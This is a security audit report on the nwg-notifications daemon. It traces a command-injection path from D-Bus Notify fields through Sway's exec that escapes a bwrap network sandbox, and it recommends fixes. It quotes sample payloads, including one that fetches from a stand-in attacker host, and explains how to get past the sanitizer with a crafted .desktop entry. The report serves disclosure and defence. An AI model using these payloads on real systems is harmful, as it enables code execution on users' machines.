# Security audit — `definition/home/pkgs/nwg-notifications.nix`

## Identity

| Field          | Value                                                                                            |
| -------------- | ------------------------------------------------------------------------------------------------ |
| Entity         | `definition/home/pkgs/nwg-notifications.nix`                                                     |
| Identity       | `f790c449f478ab6755080deb9e1618f19e7b06513d03c6cc41cef0ee64f9b5b8`                               |
| Host release   | `nixos-26.11`                                                                                    |
| Auditing model | `opencode/deepseek-v4.1-flash-free`                                                              |
| Recipe digest  | `sha256:abf6ec0c40acad0944226449d3d3dcf9bc5fab16a057a5519f6973390375d4f4`                        |
| Patch digest   | `sha256:2f92ccec85af28c9275a2fbb151cb720167b3d002e98157b3c294339036ffe5518`                      |
| Workspace      | `/home/otakutyrant/tmp/dotfiles-audits/herdr-nwg-notifications-definition-opencode-f790c449f478` |

**Status: `critical-found`.**

## Critical finding

### Untrusted notification click executes an attacker-chosen command through Sway

The daemon takes the `app_name` argument and the `desktop-entry` hint from an
incoming D-Bus `Notify` call, keeps them unvalidated, and uses them as a command
when the notification popup is clicked. The only sanitizer removes a small set
of shell metacharacters but permits `sh -c '...'`, which Sway then evaluates.
The spawned process is started by Sway, not by the bwrap-wrapped daemon, so the
package's `--unshare-net` isolation does not cover it.

#### Exact click-path evidence

| Step                             | Exact location                                               | Evidence                                                                                                                                         |
| -------------------------------- | ------------------------------------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------ |
| Attacker-controlled app name     | `work/src/nwg-notifications-0.7.0/src/dbus.rs:509`           | `let app_name: String = params.child_value(0).get().unwrap_or_default();`                                                                        |
| Attacker-controlled desktop hint | `work/src/nwg-notifications-0.7.0/src/dbus.rs:525`           | `let desktop_entry = extract_hint::<String>(&hints_variant, "desktop-entry");`                                                                   |
| Stored without validation        | `work/src/nwg-notifications-0.7.0/src/dbus.rs:538`           | `desktop_entry,` in the `Notification` built at `dbus.rs:526-539`                                                                                |
| Popup gate                       | `work/src/nwg-notifications-0.7.0/src/app.rs:438`            | `if state_notify.borrow().should_show_popup(notif.urgency) {`                                                                                    |
| DND precondition                 | `work/src/nwg-notifications-0.7.0/src/state.rs:187-193`      | Popups show when `dnd == false`; during DND only `Urgency::Critical` shows                                                                       |
| Click handler entry              | `work/src/nwg-notifications-0.7.0/src/ui/popup.rs:94-117`    | `GestureClick::new()`, `click.connect_released(...)`, then `win.add_controller(click);` at `popup.rs:117`                                        |
| Raw values passed to focus       | `work/src/nwg-notifications-0.7.0/src/ui/popup.rs:106-110`   | `focus_app(&notif_app, notif_desktop.as_deref(), ...)`                                                                                           |
| Launch fallback                  | `work/src/nwg-notifications-0.7.0/src/ui/popup.rs:367-371`   | `let class_to_find = desktop_entry.unwrap_or(app_name);` then `launch_via_compositor(&get_exec(class_to_find, ...).unwrap_or_else(               |     | class_to_find.to_string()), compositor)` |
| Desktop-file path construction   | vendor `nwg-common-0.7.0/src/desktop/icons.rs:63-81`         | `let path = dir.join(format!("{}.desktop", name));` over `app_name`, lowercase, hyphen/space variants; absolute values and `..` are not rejected |
| `Exec=` extraction               | vendor `nwg-common-0.7.0/src/desktop/icons.rs:27-41`         | `find_desktop_file(...)` then `strip_field_codes(&entry.exec)`                                                                                   |
| Compositor launch call           | vendor `nwg-common-0.7.0/src/launch.rs:158-172`              | `pub fn launch_via_compositor(command: &str, ...)`, logging `Launching via compositor: {}` then `compositor.exec(command)`                       |
| Sway command construction        | vendor `nwg-common-0.7.0/src/compositor/sway/mod.rs:121-123` | `let sanitized = super::sanitize_exec_command(cmd);` then `self.run_command(&format!("exec {}", sanitized))`                                     |
| Sanitizer scope                  | vendor `nwg-common-0.7.0/src/compositor/mod.rs:139-142`      | Filters exactly `;`, `` ` ``, `$`, `\|`, `&`, `\n`, `\r`; it does not reject quotes, spaces, `sh -c`, absolute paths, or `..`                    |

The Sway backend sends the resulting string over the compositor IPC socket as an
`exec` command. Sway evaluates that argument with a shell. A payload such as
`sh -c 'id'` or `sh -c 'curl http://attacker.example/x'` contains no filtered
character, so it survives `sanitize_exec_command` and runs.

#### Why `--unshare-net` does not contain it

The wrapper built by `lib/no-network.nix:45-47` is:

```text
bwrap --unshare-net --bind / / --proc /proc --dev-bind /dev /dev -- <daemon>
```

That places only the daemon process in the isolated network namespace. The click
path does not create a local child: it calls `compositor.exec`, which writes to
the Sway IPC socket. Sway is outside the bwrap namespace and spawns the command
in the normal session environment, so the attacker's process can open network
sockets even though the daemon itself cannot.

#### Reachability preconditions

- The daemon owns `org.freedesktop.Notifications` and accepts `Notify` from any
  session-bus client, including a sandboxed application permitted to use the
  bus. `app_name` and the `desktop-entry` hint are ordinary D-Bus arguments, not
  privileged fields.
- A popup must be shown: DND must be off, or the notification must use
  `Urgency::Critical`; `max_popups` must not have removed the target.
- The user must click the popup body. Clicking an action button emits
  `ActionInvoked` and does not take this path; the body click does.
- No running compositor client may match the supplied candidate. An attacker can
  choose a non-matching value, and can keep the visible label benign by
  supplying `desktop-entry` that points to an attacker-controlled `.desktop`
  file whose `Exec=` carries the payload.
- The configured service uses `--wm sway`
  (`home/options/services/nwg-notifications.nix:17`), so the Sway `exec` backend
  above is the active one.

#### Impact

Any session-bus client can cause arbitrary command execution as the user after
one click on a notification toast. Because Sway performs the spawn outside the
bubblewrap namespace, the command also escapes the package's network boundary.
The local popup patch does not touch this path.

## Verified evidence

### Integrity and build provenance

- Crates.io 0.7.0 tarball SHA-256:
  `d815fe8dd0aa65c6a6113702349bf5470f11f2462713b2edaa434252a3a1603f`.
- Unpacked source tree: `nix hash path --sri work/src/nwg-notifications-0.7.0` =
  `sha256-Hgr6lrtpvyO1JEY+WW5K1kdkkU65KFWU13TjNoiE5jY=`, exactly
  `fetchCrate.hash` at `home/pkgs/nwg-notifications.nix:20`.
- The vendor staging path referenced by the build derivation,
  `/nix/store/wgb0aa41yfmf143jz3zvs0q9hnbbmn5n-nwg-notifications-0.7.0-vendor-staging`,
  has NAR hash `sha256-wOkPp3KY/8lRPK7Q3O07EBsGzS4YP7Mks+0pc2iMn8Q=`, exactly
  the recipe `cargoHash` at `home/pkgs/nwg-notifications.nix:23`; the derivation
  records `method: nar` for that output.
- Installed artifact
  `/nix/store/9y3m4hn83qlcnbb3gw35qp7dq9v6nfpm-nwg-notifications-0.7.0`: NAR
  `sha256-vhc8LxDLWpPL+eW0zNn6a675KBXk1AWPu4AG8W1j/tU=`. Deriver:
  `/nix/store/9v1fpa2aag90m6yv2l7in9k1hvz2r2g5-nwg-notifications-0.7.0.drv`.
- Profile wrapper
  `/nix/store/5vm0kfvmqx6pvq91hbk7jj8ilw015b0v-nwg-notifications-without-network`:
  NAR `sha256-DSeD8GAlU3tfZDN6yre8AJ/83KBDxFXRXCjuuUhChjs=`.
- ELF: `NEEDED libgtk4-layer-shell.so.0` and `libgtk-4.so.1`; RUNPATH resolves
  to gtk4 4.24.1 and gtk4-layer-shell 1.3.0. The artifact installs only
  `bin/nwg-notifications` (the `makeBinaryWrapper` GSettings/icon wrapper) and
  `bin/.nwg-notifications-wrapped`.
- The local patch changes `src/ui/popup.rs` (summary line count, unframed action
  buttons) and `src/assets/notifications.css` (white action labels). The
  installed binary contains the patched `button.popup-action-btn label` rule.
- No `build.rs`; no shell install hook; no HTTP/network/`Command` API in the
  audited crate source except `pkill` at `src/waybar.rs:110`. The service is a
  user unit started without `--persist`.

### Scanner

OSV-Scanner 2.7.0 scanned the exact `Cargo.lock`; 151 packages were parsed. Exit
status `1` means vulnerabilities were reported, not that the scan failed. The
exact command, start/end times, coverage limits, and sanitized output are
preserved in `scanner.txt`. Advisories reported: `RUSTSEC-2026-0486` (rustix
1.1.4), and `RUSTSEC-2026-0649`, `RUSTSEC-2026-0650`, `RUSTSEC-2026-0659`
(serde_json 1.0.151).

## Skipped non-critical findings

Non-critical scanner advisories and hardening observations were skipped as
report findings, as required. Their scanner coverage remains in `scanner.txt`;
no further detail is recorded here.

## Limitations

- `assignment.json` was absent from the workspace and session directories.
  Identity, artifact NAR, wrapper NAR, recipe digest, and patch digest were
  verified against `audits/ledger.md` and `audits/inventory.json`, which agree
  with the observed store paths.
- The artifact was not rebuilt bit-for-bit. Provenance was established from the
  deriver, the verified source/cargo hashes, the patched strings in the
  installed binary, and ELF linkage.
- The daemon was not run against a live Sway session. The execution path is
  established statically from the cited source; no live exploit was executed.
- OSV coverage is known-vulnerability matching over the dependency lock, with no
  Rust call-graph analysis or runtime testing. Absence of other scanner findings
  is not proof of absence of other vulnerabilities.
- UI modules outside the click/focus path were not exhaustively line-reviewed; a
  source-wide search found no additional process-spawning or network APIs.

## Next step

Patch `focus_app` so it never treats raw notification `app_name` or
`desktop-entry` as a command. Accept only a validated desktop ID resolved inside
the fixed application directories, reject absolute paths, path separators, and
`..`, and remove the raw `class_to_find` fallback. Report the same issue to
upstream `nwg-common`. Until a fix is deployed, treat a click on an untrusted
notification as granting command execution as the user, outside the package's
network sandbox.
